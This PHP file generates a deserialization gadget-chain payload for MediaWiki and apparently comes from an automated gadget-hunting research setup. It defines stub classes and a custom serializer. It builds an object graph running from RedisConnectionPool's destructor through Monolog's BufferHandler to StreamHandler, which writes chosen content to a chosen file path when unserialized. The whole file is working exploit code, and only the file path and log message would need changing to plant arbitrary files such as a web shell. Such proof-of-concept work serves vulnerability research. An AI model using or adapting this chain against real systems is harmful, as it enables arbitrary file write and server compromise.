<?php
/**
 * PHP deserialization-chain payload generator
 * project: mediawiki  chain: fw-5
 * chain: Wikimedia\ObjectCache\RedisConnectionPool::__destruct → $conn->close()` → `BufferHandler::flush` → `StreamHandler::write → fopen` + `fwrite
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fw-5.php > payload.ser
 */

namespace Wikimedia\ObjectCache {
#[\AllowDynamicProperties]
class RedisConnectionPool {
    public $persistent;
    public $connections;
    public $downServers;
    public $idlePoolSize;
    public $logger;
}
}

namespace Monolog\Handler {
#[\AllowDynamicProperties]
class BufferHandler {
    public $handler;
    public $bufferSize;
    public $bufferLimit;
    public $flushOnOverflow;
    public $buffer;
    public $initialized;
    public $level;
    public $bubble;
    public $processors;
}

#[\AllowDynamicProperties]
class StreamHandler {
    public $streamChunkSize;
    public $stream;
    public $url;
    public $errorMessage;
    public $filePermission;
    public $useLocking;
    public $fileOpenMode;
    public $dirCreated;
    public $retrying;
    public $level;
    public $bubble;
    public $processors;
    public $formatter;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Wikimedia\\ObjectCache\\RedisConnectionPool'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00persistent", "\x00*\x00connections", "\x00*\x00downServers", "\x00*\x00idlePoolSize", "\x00*\x00logger"];
setp($v1, "persistent", false);
$v6 = (new \ReflectionClass('Monolog\\Handler\\BufferHandler'))->newInstanceWithoutConstructor();
$v6->__props = ["\x00*\x00handler", "\x00*\x00bufferSize", "\x00*\x00bufferLimit", "\x00*\x00flushOnOverflow", "\x00*\x00buffer", "\x00*\x00initialized", "\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors"];
$v7 = (new \ReflectionClass('Monolog\\Handler\\StreamHandler'))->newInstanceWithoutConstructor();
$v7->__props = ["\x00*\x00streamChunkSize", "\x00*\x00stream", "\x00*\x00url", "\x00Monolog\\Handler\\StreamHandler\x00errorMessage", "\x00*\x00filePermission", "\x00*\x00useLocking", "\x00*\x00fileOpenMode", "\x00Monolog\\Handler\\StreamHandler\x00dirCreated", "\x00Monolog\\Handler\\StreamHandler\x00retrying", "\x00*\x00level", "\x00*\x00bubble", "\x00*\x00processors", "\x00*\x00formatter"];
setp($v7, "streamChunkSize", 65536);
setp($v7, "stream", null);
setp($v7, "url", "/data/phpggc-hunt/projects/mediawiki/exh/proof/fw-5.raw");
setp($v7, "errorMessage", null);
setp($v7, "filePermission", null);
setp($v7, "useLocking", false);
setp($v7, "fileOpenMode", "w");
setp($v7, "dirCreated", null);
setp($v7, "retrying", false);
setp($v7, "level", 0);
setp($v7, "bubble", true);
setp($v7, "processors", []);
setp($v7, "formatter", null);
setp($v6, "handler", $v7);
setp($v6, "bufferSize", 1);
setp($v6, "bufferLimit", 0);
setp($v6, "flushOnOverflow", false);
$v30 = new DT("O:8:\"DateTime\":3:{s:4:\"date\";s:19:\"1970-01-01 00:00:00\";s:13:\"timezone_type\";i:3;s:8:\"timezone\";s:3:\"UTC\";}");
setp($v6, "buffer", [0 => ["message" => "HUNT_FW_mediawiki-5 arbitrary content", "level" => 200, "level_name" => "INFO", "channel" => "exh", "datetime" => $v30, "extra" => []]]);
setp($v6, "initialized", true);
setp($v6, "level", 0);
setp($v6, "bubble", true);
setp($v6, "processors", []);
setp($v1, "connections", [0 => [0 => ["conn" => $v6]]]);
setp($v1, "downServers", []);
setp($v1, "idlePoolSize", 0);
setp($v1, "logger", null);

echo hunt_ws($v1);
}
